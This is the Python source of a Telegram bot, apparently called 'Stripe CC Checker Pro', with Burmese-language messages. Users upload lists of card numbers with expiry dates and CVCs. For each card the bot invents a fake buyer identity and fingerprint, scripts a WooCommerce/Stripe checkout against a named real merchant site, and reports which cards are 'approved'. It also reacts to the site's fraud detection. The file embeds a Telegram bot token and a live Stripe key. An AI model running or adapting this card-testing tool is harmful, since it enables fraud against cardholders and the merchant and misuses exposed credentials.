import os, time
import re
import traceback
import html
import asyncio
import logging
import threading
import string
import json
from colorama import Fore, Back, Style, init
from faker import Faker
from flask import Flask

from telegram import Update, InlineKeyboardMarkup, InlineKeyboardButton
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    filters,
    ContextTypes,
)

# မိတ်ဆွေ၏ API ဖိုင်မှ function များ
from strip import st_api, aff_api, get_address, gen_email, gen_phone, generate_fingerprint, sripe_sid, h_ead

from tes import f_step, step_2, make_id, f_token, js_data

TOKEN = "8503022811:AAGDo476UYEbsnwi-zNwLZRQWL97v2vdQDg"
ADMIN_ID = 6164375935  

fake = Faker("en_US")
cha = string.ascii_lowercase

user_states = {}
is_running = {}
user_progress = {}
user_configs = {}

# ==========================================
# Data Configuration Management
# ==========================================

PM2 = """
━━━━━━━━━━━━━━━━━━━━━━
 WAITING FOR STRIPE PAYMENT..
━━━━━━━━━━━━━━━━━━━━━━
"""
wp_s = """
━━━━━━━━━━━━━━━━━━━━━━━━
 WAITING FOR WPSESSION...
━━━━━━━━━━━━━━━━━━━━━━━━   
"""
wm = """
━━━━━━━━━━━━━━━━━━━━━━━━
 WAITING FOR WP NONCE...
━━━━━━━━━━━━━━━━━━━━━━━━   
"""
JMSG = """
━━━━━━━━━━━━━━━━━━━━━━━━
 WAITING FOR JS SESSION...
━━━━━━━━━━━━━━━━━━━━━━━━   
"""
TK_F = """
━━━━━━━━━━━━━━━━━━━━━━━━
 WAITING FOR FRAUD TOKEN...
━━━━━━━━━━━━━━━━━━━━━━━━   
"""

async def pend(context, chat_id, msg):
    ds = await context.bot.send_message(chat_id, msg)
    return ds
async def ed_msg(context, mg1, chat_id, message_id):
    try:
        await context.bot.edit_message_text(
        mg1,
        chat_id=chat_id,
        message_id=message_id,
        parse_mode=ParseMode.HTML
        )
    except asyncio.CancelledError:
        pass


frames = [
    "⬛⬛⬛⬛⬛⬛⬛⬛",
    "🟦⬛⬛⬛⬛⬛⬛⬛",
    "🟦🟦⬛⬛⬛⬛⬛⬛",
    "🟦🟦🟦⬛⬛⬛⬛⬛",
    "🟦🟦🟦🟦⬛⬛⬛⬛",
    "🟦🟦🟦🟦🟦⬛⬛⬛",
    "🟦🟦🟦🟦🟦🟦⬛⬛",
    "🟦🟦🟦🟦🟦🟦🟦⬛",
    "🟦🟦🟦🟦🟦🟦🟦🟦",
    "⬛🟦🟦🟦🟦🟦🟦🟦",
    "⬛⬛🟦🟦🟦🟦🟦🟦",
    "⬛⬛⬛🟦🟦🟦🟦🟦",
    "⬛⬛⬛⬛🟦🟦🟦🟦",
    "⬛⬛⬛⬛⬛🟦🟦🟦",
    "⬛⬛⬛⬛⬛⬛🟦🟦",
    "⬛⬛⬛⬛⬛⬛⬛🟦",
]


async def animate_waiting(context, chat_id, message_id, ms):
    i = 0
    try:
        while True:
            frame = frames[i % len(frames)]
            await context.bot.edit_message_text(
                f"{frame}\n {ms}",
                chat_id=chat_id,
                message_id=message_id
            )
            await asyncio.sleep(0.01)
            i += 1
    except asyncio.CancelledError:
        pass




def get_user_config(chat_id):
    """User အလိုက် Data သတ်မှတ်ခြင်း (Admin သာလျှင် Default Data ရမည်)"""
    if chat_id not in user_configs:
        if chat_id == ADMIN_ID:
            
            user_configs[chat_id] = {
                'data_1': """
&allow_redisplay=unspecified&payment_user_agent=stripe.js%2F01fea00c60%3B+stripe-js-v3%2F01fea00c60%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Faffordabledowntownstorage.com&time_on_page=97024&client_attribution_metadata[client_session_id]=9e461503-a6fd-4cf9-96ac-474b7a8d9599&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_id]=elements_session_1mbGPdYU5Z7&client_attribution_metadata[elements_session_config_id]=3585b99e-5791-494b-b892-540c99994a9e&client_attribution_metadata[merchant_integration_additional_elements][0]=payment&guid=1ba42696-838d-481e-97c2-0f6546b4185de549d3&muid=3518d8b0-0469-4560-92ef-cb8fb33223cd4c70f2&sid=3ca1b2d4-9c25-4a7f-9ce4-2c6d65fa1e3c0da2c2&key=pk_live_51ETDmyFuiXB5oUVxaIafkGPnwuNcBxr1pXVhvLJ4BrWuiqfG6SldjatOGLQhuqXnDmgqwRA7tDoSFlbY4wFji7KR0079TvtxNs&_stripe_account=acct_1MBmOgC0W0a56EhF""",
                
                'data_2': "904f4afa91"
            }
        else:
            # သာမန် User များအတွက် အလွတ် (None) အဖြစ်သာ စတင်မည်
            user_configs[chat_id] = {'data_1': None, 'data_2': None}
            
    return user_configs[chat_id]

# ==========================================
# Flask & Helpers
# ==========================================
logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)

app_flask = Flask(__name__)
@app_flask.route('/')
def home():
    return "Bot is running..."

def run_flask():
    port = int(os.environ.get("PORT", 8080)) 
    app_flask.run(host='0.0.0.0', port=port)

async def auto_delete_message(context: ContextTypes.DEFAULT_TYPE, chat_id: int, message_id: int, delay: int):
    await asyncio.sleep(delay)
    try:
        await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception:
        pass

# ==========================================
# UI, Buttons & Commands
# ==========================================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    welcome_msg = (
        "<b>🌟 Welcome to Stripe CC Checker Pro</b>\n\n"
        "စစ်ဆေးလိုသော လုပ်ငန်းစဉ်ကို အောက်ပါ Menu မှ ရွေးချယ်ပါ။\n"
        "⚡ <i>Fast & Asynchronous Checking System</i>"
    )
    keyboard = [
        [InlineKeyboardButton("▶️ Start Checking", callback_data='run_api'),
         InlineKeyboardButton("🛑 Stop", callback_data='stop')],
        [InlineKeyboardButton("⚙️ Update Data Settings", callback_data='update_data')],
        [InlineKeyboardButton("🗑️ Delete Old File", callback_data='delete_file')],
        [InlineKeyboardButton("ℹ️ About Developer", callback_data='about')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await context.bot.send_message(chat_id, welcome_msg, parse_mode=ParseMode.HTML, reply_markup=reply_markup)


async def delete_file_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    combo_filename = f"CCS_{chat_id}.txt"
    if os.path.exists(combo_filename):
        os.remove(combo_filename)
        user_progress[chat_id] = 0
        is_running[chat_id] = False
        await update.message.reply_text("🗑️ <b>သင်၏ Combo ဖိုင်ဟောင်းကို အောင်မြင်စွာ ဖျက်ပစ်လိုက်ပါပြီ။</b>", parse_mode=ParseMode.HTML)
    else:
        await update.message.reply_text("⚠️ သင့်တွင် ဖျက်ရန် ဖိုင်ဟောင်း မရှိပါ။")

async def run_api_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await trigger_run_api(update.effective_chat.id, context)

async def trigger_run_api(chat_id: int, context: ContextTypes.DEFAULT_TYPE):
    config = get_user_config(chat_id)
    
 #   if chat_id != ADMIN_ID and (not config.get('data_1') or not config.get('data_2')):
   #     await context.bot.send_message(
   #         chat_id=chat_id,
   #         text="⚠️ <b>လိုအပ်ချက်ရှိနေပါသည်!</b>\n\nစတင်ရန် သင်၏ကိုယ်ပိုင် <code>data_1, data_2, data_3</code> များကို အရင်ဆုံး ထည့်သွင်းပေးရပါမည်။\nကျေးဇူးပြု၍ <b>Update Data Settings</b> ခလုတ်ကို နှိပ်ပါ။", 
    #        parse_mode=ParseMode.HTML
    #    )
     #   return

    combo_filename = f"CCS_{chat_id}.txt"
    if os.path.exists(combo_filename):
        keyboard = [
            [InlineKeyboardButton("🔄 Resume Old File", callback_data='resume_file')],
            [InlineKeyboardButton("🆕 Upload New File", callback_data='new_file')]
        ]
        await context.bot.send_message(
            chat_id=chat_id,
            text="📂 <b>ဖိုင်ဟောင်း တွေ့ရှိပါသည်။</b>\nယခင် စစ်လက်စဖိုင်ကို ဆက်စစ်မလား၊ သို့မဟုတ် ဖိုင်အသစ်တင်မလား ရွေးချယ်ပါ။", 
            reply_markup=InlineKeyboardMarkup(keyboard), parse_mode=ParseMode.HTML
        )
    else:
        user_states[chat_id] = 'awaiting_file'
        await context.bot.send_message(chat_id, "📂 ကျေးဇူးပြု၍ စစ်ဆေးလိုသော <b>.txt ဖိုင် (Combo)</b> ကို ပို့ပေးပါ။", parse_mode=ParseMode.HTML)

async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if is_running.get(chat_id):
        is_running[chat_id] = False
        await update.message.reply_text("🛑 <b>လုပ်ငန်းစဉ်များကို ရပ်တန့်ရန် ညွှန်ကြားလိုက်ပါပြီ။</b>", parse_mode=ParseMode.HTML)
    else:
        await update.message.reply_text("⚠️ လက်ရှိ Run နေသော လုပ်ငန်းစဉ် မရှိပါ။")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer() 
    chat_id = update.effective_chat.id
    
    try:
        if query.data == 'run_api':
            await trigger_run_api(chat_id, context)
            
        elif query.data == 'resume_file':
            await context.bot.send_message(chat_id, "🔄 <b>ယခင်ဖိုင်ကို ဆက်လက် စစ်ဆေးနေပါပြီ...</b>", parse_mode=ParseMode.HTML)
            asyncio.create_task(process_combo_file(chat_id, context, f"CCS_{chat_id}.txt"))
            
        elif query.data == 'new_file':
            user_states[chat_id] = 'awaiting_file'
            await context.bot.send_message(chat_id, "📂 <b>ဖိုင်အသစ် တင်ရန်:</b>\nကျေးဇူးပြု၍ .txt ဖိုင် (Combo) အသစ်ကို ပို့ပေးပါ။", parse_mode=ParseMode.HTML)
            
        elif query.data == 'stop':
            if is_running.get(chat_id):
                is_running[chat_id] = False
                await context.bot.send_message(chat_id, "🛑 <b>လုပ်ငန်းစဉ်များကို ရပ်တန့်ရန် ညွှန်ကြားလိုက်ပါပြီ။</b>", parse_mode=ParseMode.HTML)
            else:
                await context.bot.send_message(chat_id, "⚠️ လက်ရှိ Run နေသော လုပ်ငန်းစဉ် မရှိပါ။")
                
        elif query.data == 'delete_file':
            combo_filename = f"CCS_{chat_id}.txt"
            if os.path.exists(combo_filename):
                os.remove(combo_filename)
                user_progress[chat_id] = 0
                is_running[chat_id] = False
                await context.bot.send_message(chat_id, "🗑️ <b>သင်၏ Combo ဖိုင်ဟောင်းကို အောင်မြင်စွာ ဖျက်ပစ်လိုက်ပါပြီ။</b>", parse_mode=ParseMode.HTML)
            else:
                await context.bot.send_message(chat_id, "⚠️ သင့်တွင် ဖျက်ရန် ဖိုင်ဟောင်း မရှိပါ။")
                
        elif query.data == 'update_data':
            config = get_user_config(chat_id)
            user_states[chat_id] = 'waiting_data_1'
            d1 = config.get('data_1')
            d1_short = str(d1)[:50] + "..." if d1 else "မရှိသေးပါ"
            
            msg = (
                f"လက်ရှိ data_1 မှာ <code>{d1_short}</code> ဖြစ်ပါသည်။\n\n"
                f"အသစ်ပြောင်းလိုသော <b>data_1</b> ကို ရိုက်ထည့်ပါ။\n"
                f"(လုပ်ငန်းစဉ်ကို ရပ်တန့်လိုပါက <code>cancel</code> ဟု ရိုက်ပို့ပါ။)"
            )
            await context.bot.send_message(chat_id, msg, parse_mode=ParseMode.HTML)
            
        elif query.data == 'about':
            about_text = (
                "👨‍💻 <b>Developer Information</b>\n\n"
                "<b>Developed By:</b> FLOW\n"
                "<b>Telegram:</b> @flow_mod\n"
                "<b>Version:</b> 3.3 (Pro - Dynamic Parse)\n\n"
                "<i>🚀 High-Performance Asynchronous Telegram Bot with Line-by-Line Auto-Save & Webhook Support.</i>"
            )
            await context.bot.send_message(chat_id, about_text, parse_mode=ParseMode.HTML)
    except Exception as e:
        logger.error(f"Error in button handler: {e}")

# ==========================================
# Data Update Text Handlers
# ==========================================
async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    state = user_states.get(chat_id)
    text = update.message.text
    config = get_user_config(chat_id)

    if text.strip().lower() == 'cancel':
        user_states[chat_id] = None
        await context.bot.send_message(chat_id, "🚫 <b>Data Update လုပ်ငန်းစဉ်ကို ရပ်ဆိုင်းလိုက်ပါသည်။</b>", parse_mode=ParseMode.HTML)
        return

    if state == 'waiting_data_1':
        config['data_1'] = text
        user_states[chat_id] = 'waiting_data_2'
        await context.bot.send_message(chat_id, "✅ data_1 ကို ပြောင်းလဲလိုက်ပါပြီ။\n\nဆက်လက်ပြီး <b>data_2</b> ကို ရိုက်ထည့်ပါ။", parse_mode=ParseMode.HTML)
        
    
        
    elif state == 'waiting_data_2':
        config['data_2'] = text
        user_states[chat_id] = None
        await context.bot.send_message(chat_id, "🎉 Data အားလုံး အောင်မြင်စွာ Update လုပ်ပြီးပါပြီ။ ယခု /run_api ကို အသုံးပြုနိုင်ပါပြီ။", parse_mode=ParseMode.HTML)
        
        
# ==========================================
# Main Processing Logic (Line by Line with Auto-Recovery)
# ==========================================
async def process_combo_file(chat_id, context, combo_filename):
    is_running[chat_id] = True
    config = get_user_config(chat_id)
    
    if chat_id not in user_progress:
        user_progress[chat_id] = 0

    while is_running.get(chat_id):
        try:
            if not os.path.exists(combo_filename):
                break
                
            with open(combo_filename, "r") as file_read:
                lines = file_read.readlines()

            if not lines:
                break

            P = lines[0].strip()
            remaining_lines = lines[1:]

            with open(combo_filename, "w") as file_write:
                file_write.writelines(remaining_lines)

            if not P:
                continue

            user_progress[chat_id] += 1
            start_num = user_progress[chat_id]
            
            n1 = P.split('|')[0]
            n = "+".join(n1[i:i+4] for i in range(0, len(n1), 4))
            mm = P.split('|')[1]
            yy = P.split('|')[2][-2:]
            cvc = P.split('|')[3]
            
            email = gen_email()
            name = fake.first_name_male() + "+" + fake.last_name()
            ph1 = gen_phone()
            street, city, state, zipcode = get_address()
            fip = generate_fingerprint()
            s_ua, s_pf, s_st, u_ag = h_ead()
            guid = make_id(18)
            
            await asyncio.sleep(1)
            sent_msg = await context.bot.send_message(chat_id, wp_s)
            anim_task = asyncio.create_task(
        animate_waiting(context, chat_id, sent_msg.message_id, wp_s))
            await asyncio.sleep(2)
            try:
                w_cart, wp_ss, s_mid, s_sid, ssid, tk_ai, tk_j = await asyncio.to_thread( 
            f_step, s_ua, s_pf, s_st, u_ag
            )
            finally:
                anim_task.cancel()
                await asyncio.gather(anim_task, return_exceptions=True)
                
            wp_ms = (f"""
 ━━━━━━━━━━━━━━━━━━━━━━━━   
 <b>WP SESSION CREATION </b>
 ━━━━━━━━━━━━━━━━━━━━━━━━   


 ━━━━━━━━━━━━━━━━━━━━━━━━
  
 <b>CartHash: </b> <code> {w_cart} </code>
 
 
 <b>WP-SESSION: </b> <code> {wp_ss} </code>
 
 ━━━━━━━━━━━━━━━━━━━━━━━━
 
""")
            wp_d = asyncio.create_task(ed_msg(context, wp_ms, chat_id, sent_msg.message_id))
    
            
            await asyncio.sleep(0.5)
            w_m1 = await context.bot.send_message(chat_id, wm)
            anim_1 = asyncio.create_task(
        animate_waiting(context, chat_id, w_m1.message_id, wm))
            
        
            try:
                wp_non = await asyncio.to_thread(
            step_2, wp_ss, w_cart, tk_ai, s_mid, s_sid, ssid, tk_j, s_ua, s_pf, s_st, u_ag
            )
            finally:
                await asyncio.sleep(2)
                anim_1.cancel()
                await asyncio.gather(anim_1, return_exceptions=True)
             
            wp_m1 = (f"""

━━━━━━━━━━━━━━━━━━━━━━━━ 
<b> WP NONCE CREATION 🆔 </b>
━━━━━━━━━━━━━━━━━━━━━━━━
    
  <b>WP-NON:</b><code> {wp_non} </code>
  
━━━━━━━━━━━━━━━━━━━━━━━━
  """)
            w_nn1 = asyncio.create_task(ed_msg(context, wp_m1, chat_id, w_m1.message_id))
            
            j_msg = await context.bot.send_message(chat_id, JMSG)
            anim_3 = asyncio.create_task(animate_waiting(context, chat_id, j_msg.message_id, JMSG))
            try:
                con_id, sess_id = await asyncio.to_thread(js_data, s_ua, s_pf, s_st, u_ag)
            finally:
                await asyncio.sleep(2)
                anim_3.cancel()
                await asyncio.gather(anim_3, return_exceptions=True)
            j_mm = f"""
━━━━━━━━━━━━━━━━━━━━━━━━    
<b> JS SESSION CREATION 🆔 </b>
━━━━━━━━━━━━━━━━━━━━━━━━    
 
━━━━━━━━━━━━━━━━━━━━━━━━    

<b> JS-CONFIG:</b><code> {con_id} </code>


<b> JS-SESSION:</b><code> {sess_id} </code>

━━━━━━━━━━━━━━━━━━━━━━━━    
  """

            j_2 = asyncio.create_task(ed_msg(context, j_mm, chat_id, j_msg.message_id))
                            
            await asyncio.sleep(0.5)
            p_1 = await context.bot.send_message(chat_id, PM2)
            anim_2 = asyncio.create_task(
        animate_waiting(context, chat_id, p_1.message_id, PM2))
            try:
                pm2, city_1, line1, state_1, zip_code, email_1, phone, n_first, n_last = await asyncio.to_thread(
                st_api, name, email, ph1, city, street, zipcode, state, n, cvc, yy, mm, sess_id, con_id, guid, s_mid, s_sid
            )
            finally:
                await asyncio.sleep(2)
                anim_2.cancel()
                await asyncio.gather(anim_2, return_exceptions=True)
            PM_2 = (f"""

━━━━━━━━━━━━━━━━━━━━━━━━
  STRIPE PAYMENT ✅
━━━━━━━━━━━━━━━━━━━━━━━━

<b> PM2: </b> <code> {pm2} </code>

━━━━━━━━━━━━━━━━━━━━━━━━

""")
            pm_d = asyncio.create_task(ed_msg(context, PM_2, chat_id, p_1.message_id))
            
            tk_m = await context.bot.send_message(chat_id, TK_F)
            anim_4 = asyncio.create_task(
        animate_waiting(context, chat_id, tk_m.message_id, TK_F))
            try:
                fd_t = await asyncio.to_thread(f_token, wp_ss, w_cart, tk_ai, s_mid, ssid, tk_j, s_ua, s_pf, s_st, u_ag)
            finally:
                await asyncio.sleep(1)
                anim_4.cancel()
                await asyncio.gather(anim_4, return_exceptions=True)
            
            F_TK = (f"""

━━━━━━━━━━━━━━━━━━━━━━━━
  FRAUD TOKEN 🆔  🎉
━━━━━━━━━━━━━━━━━━━━━━━━

<b> F-TOKEN: </b> <code> {fd_t} </code>

━━━━━━━━━━━━━━━━━━━━━━━━

""")
            
            
            f_tt = await asyncio.create_task(ed_msg(context, F_TK, chat_id, tk_m.message_id))
            
            asyncio.create_task(auto_delete_message(context, chat_id, sent_msg.message_id, 1))
            asyncio.create_task(auto_delete_message(context, chat_id, w_m1.message_id, 1))
            asyncio.create_task(auto_delete_message(context, chat_id, p_1.message_id, 1))
            asyncio.create_task(auto_delete_message(context, chat_id, tk_m.message_id, 1))
            asyncio.create_task(auto_delete_message(context, chat_id, j_msg.message_id, 1))
            
            X2 = (f"""
━━━━━━━━━━━━━━━━━━━━━━━━
  ALL SESSION COMPLETE 🎉
━━━━━━━━━━━━━━━━━━━━━━━━

<b> WP-SESSION:</b><code> {wp_ss} </code>


<b> WP-CartHash:</b><code> {w_cart} </code>


<b> WP-NONCE:</b><code> {wp_non} </code>


<b> JS-SESSION:</b><code> {sess_id} </code>


<b> JS-CONFIG:</b><code> {con_id} </code>


<b> PM2:</b><code> {pm2} </code>


<b> FRAUD-TOKEN:</b><code> {fd_t} </code>


━━━━━━━━━━━━━━━━━━━━━━━━            


""")
            x_1 = await context.bot.send_message(chat_id, X2, parse_mode=ParseMode.HTML)
            
            
            if fd_t == "Error":
                fd_t = "Error"
            else:
                fd_t = "Error"
            msg1, msg2 = await asyncio.to_thread(
                aff_api, n_first, n_last, line1, city_1, state_1, zip_code, phone, email_1, pm2, fip, wp_non, s_ua, s_pf, s_st, u_ag, s_mid, s_sid, wp_ss, w_cart, ssid, tk_ai, tk_j, fd_t
            )
            await asyncio.sleep(1)
            
            
            msgstr = str(msg1)
            msg_tr = re.sub(r'<[^>]+>', '', str(msgstr)).strip()
            msg_str = "".join(msg_tr.strip().split("\n" "\t"))
            is_approved = False
            charge_type = ""
            
            if msg2 == "success":
                is_approved = True
                charge_type = "PAYMENT SUCCESS 25$ ✅"
            elif "Thank" in msg_str:
                is_approved = True
                charge_type = "APPROVED CHARGE 1$ ✅"
            elif "insufficient funds" in msg_str.lower():
                is_approved = True
                charge_type = "APPROVED (LOW BALANCE) ✅"
            elif "security code is incorrect" in msg_str.lower() or "zip incorrect" in msg_str.lower():
                is_approved = True
                charge_type = "APPROVED (CCN/ZIP INCORRECT) ✅"

            if is_approved:
                succ_t = f"""
🌟 <b>[✓] Card {start_num} | {charge_type}</b>
<code>{P}</code>

<blockquote>{msg_str[:300]}...</blockquote>

<blockquote> 

<b>SESSION 🆔 </b>
{wp_ss}

<b> CART HASH 🆔</b>
{w_cart}

<b> CHECKOUT NONCE 🆔</b>
{wp_non}

</blockquote>
"""
                sent_msg = await context.bot.send_message(chat_id, succ_t, parse_mode=ParseMode.HTML)
                await context.bot.pin_chat_message(chat_id=chat_id, message_id=sent_msg.message_id)
                asyncio.create_task(auto_delete_message(context, chat_id, x_1.message_id, 1))
                
            elif "your payment was not processed" in msg_str.lower():
                
                w_ms = f"""

        ⬇️ TIME DOWN MODE ON CARD {start_num}

        {P}
                
        <blockquote>
        Payment Waiting Time 10 Minutes ⌛
                
        <b>After Time We try Again</b>
        </blockquote>

        <blockquote>
        {msg_str[:300]}...
        </blockquote>

                """
                w_msg = await context.bot.send_message(chat_id, w_ms, parse_mode=ParseMode.HTML)
                await asyncio.sleep(120)
                asyncio.create_task(auto_delete_message(context, chat_id, w_msg.message_id, 60))
            elif "success" in msg_str.lower():
                is_approved = True
                charge_type = " PAYMENT SUCCESS $25 "
            else:
                if "not able to process this payment" in msg_str or "unable to process your order" in msg_str:
                    is_running[chat_id] = False
                    frau_msg = f"""
❌ <b>Card {start_num} | DECLINED</b>
<code>{P}</code>

<blockquote> 

⚠️Fraud Detect  From Site We Delete 

Your Running  Process  and 
 get new API Data   From Site 
 <a href="https://affordabledowntownstorage.com"> Here The Site Link </a>
 
</blockquote>

<b> MESSAGE FROM SITE ⬇️</b>
<blockquote> 
{msg_str[:1000]}
</blockquote>
"""                   
                    f_msg = await context.bot.send_message(chat_id, frau_msg, parse_mode=ParseMode.HTML)
                    asyncio.create_task(auto_delete_message(context, chat_id, f_msg.message_id, 60))
                    asyncio.create_task(auto_delete_message(context, chat_id, x_1.message_id, 1))
                    
                else:        
                    fail_t = f"""
❌ <b>Card {start_num} | DECLINED</b>
<code>{P}</code>

<blockquote>{msg_str[:500]}</blockquote>



<blockquote> 

<b>SESSION 🆔 </b>
{wp_ss}

<b> CART HASH 🆔</b>
{w_cart}

<b> CHECKOUT NONCE 🆔</b>
{wp_non}

</blockquote>
"""
                    sent_fail_msg = await context.bot.send_message(chat_id, fail_t, parse_mode=ParseMode.HTML)
                    asyncio.create_task(auto_delete_message(context, chat_id, sent_fail_msg.message_id, 30))
                    asyncio.create_task(auto_delete_message(context, chat_id, x_1.message_id, 1))
                    
         
                        
        except Exception as loop_error:
            err_msg = f"⚠️ Card {start_num} တွင် ပြဿနာရှိ၍ ကျော်သွားပါသည်: <code>{n1 if 'n1' in locals() else 'Unknown'}</code>\n{loop_error}"
            er_m1 = await context.bot.send_message(chat_id, err_msg, parse_mode=ParseMode.HTML)
            await asyncio.sleep(3)
            asyncio.create_task(auto_delete_message(context, chat_id, er_m1.message_id, 30))
            continue

    if is_running.get(chat_id) == False:
        c_ms1 = await context.bot.send_message(chat_id, "🛑 <b>လုပ်ငန်းစဉ်ကို User မှ ရပ်တန့်လိုက်ပါသည်။</b>", parse_mode=ParseMode.HTML)
        asyncio.create_task(auto_delete_message(context, chat_id, c_ms1.message_id, 30))
    else:
        await context.bot.send_message(chat_id, "🎉 <b>လုပ်ငန်းစဉ် အားလုံး အဆုံးသတ်သွားပါပြီ။</b>", parse_mode=ParseMode.HTML)
        user_progress[chat_id] = 0 
        if os.path.exists(combo_filename):
            os.remove(combo_filename)

    is_running[chat_id] = False
    user_states[chat_id] = None


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if user_states.get(chat_id) != 'awaiting_file':
        await context.bot.send_message(chat_id, "⚠️ ဖိုင်တင်ရန် <b>Start Checking</b> ခလုတ် သို့မဟုတ် /run_api ကို အရင်နှိပ်ပါ။", parse_mode=ParseMode.HTML)
        return

    doc = update.message.document
    if not doc.file_name.endswith('.txt'):
        x_m1 = await context.bot.send_message(chat_id, "❌ ကျေးဇူးပြု၍ .txt ဖိုင်ကိုသာ ပို့ပေးပါ။")
        asyncio.create_task(auto_delete_message(context, chat_id, x_m1.message_id, 120))
        return

    d_m1 = await context.bot.send_message(chat_id, "📥 ဖိုင်လက်ခံရရှိပါပြီ။ ဒေါင်းလုဒ်ဆွဲနေပါတယ်...")
    user_states[chat_id] = 'processing'
    
    combo_filename = f"CCS_{chat_id}.txt"
    file = await context.bot.get_file(doc.file_id)
    await file.download_to_drive(custom_path=combo_filename)
    
    user_progress[chat_id] = 0 
    asyncio.create_task(process_combo_file(chat_id, context, combo_filename))
    asyncio.create_task(auto_delete_message(context, chat_id, d_m1.message_id, 60))

# ==========================================
# Error Handler & Main
# ==========================================
async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Exception while handling an update:", exc_info=context.error)
    tb_list = traceback.format_exception(None, context.error, context.error.__traceback__)
    tb_string = "".join(tb_list)

    if update and hasattr(update, 'effective_chat') and update.effective_chat:
        chat_id = update.effective_chat.id
        await context.bot.send_message(
            chat_id=chat_id,
            text=f"🚨 <b>System Error!</b>\nBot ခေတ္တရပ်သွားပါသည်။ ပြန်လည်စတင်ရန် /run_api ကိုနှိပ်ပါ။\n<pre>{html.escape(tb_string[:1000])}</pre>",
            parse_mode=ParseMode.HTML
        )
        is_running[chat_id] = False

def main():
    app = Application.builder().token(TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("run_api", run_api_cmd)) 
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("delete_file", delete_file_cmd)) 
    
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_error_handler(error_handler)
    
    print("Starting Flask Server...")
    flask_thread = threading.Thread(target=run_flask)
    flask_thread.daemon = True
    flask_thread.start()

    print("Bot is successfully running with Version 3.3 Pro Features...")
    app.run_polling()

if __name__ == "__main__":
    main()
